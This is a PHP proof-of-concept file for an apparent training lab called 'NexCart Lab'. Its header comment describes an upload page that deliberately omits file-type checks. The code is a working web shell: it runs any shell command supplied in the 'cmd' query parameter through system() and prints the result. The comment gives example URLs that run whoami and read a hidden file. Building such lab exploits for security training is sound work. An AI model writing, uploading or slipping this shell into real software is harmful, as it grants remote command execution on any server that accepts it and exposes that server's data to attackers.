<?php
/**
 * NexCart Lab — unrestricted-upload PoC
 * -------------------------------------
 * This does ONE thing: run a shell command and print the output. It only
 * works because /admin/upload.php (deliberately) never checks what kind
 * of file it's been handed before saving it into a web-executable
 * directory. That missing check is the vulnerability — this file is
 * just how you prove it's exploitable.
 *
 * Usage, once uploaded via the NexCart admin panel's Media Upload page:
 *   http://<target>/admin/uploads/webshell.php?cmd=whoami
 *   http://<target>/admin/uploads/webshell.php?cmd=cat+/var/www/secret/.hidden_admin_notice
 *
 * For use only against your own local nexcart-lab container.
 */
if (isset($_GET['cmd'])) {
    echo '<pre>';
    system($_GET['cmd']);
    echo '</pre>';
} else {
    echo 'nexcart-lab upload PoC is live. Pass a command, e.g. ?cmd=whoami';
}
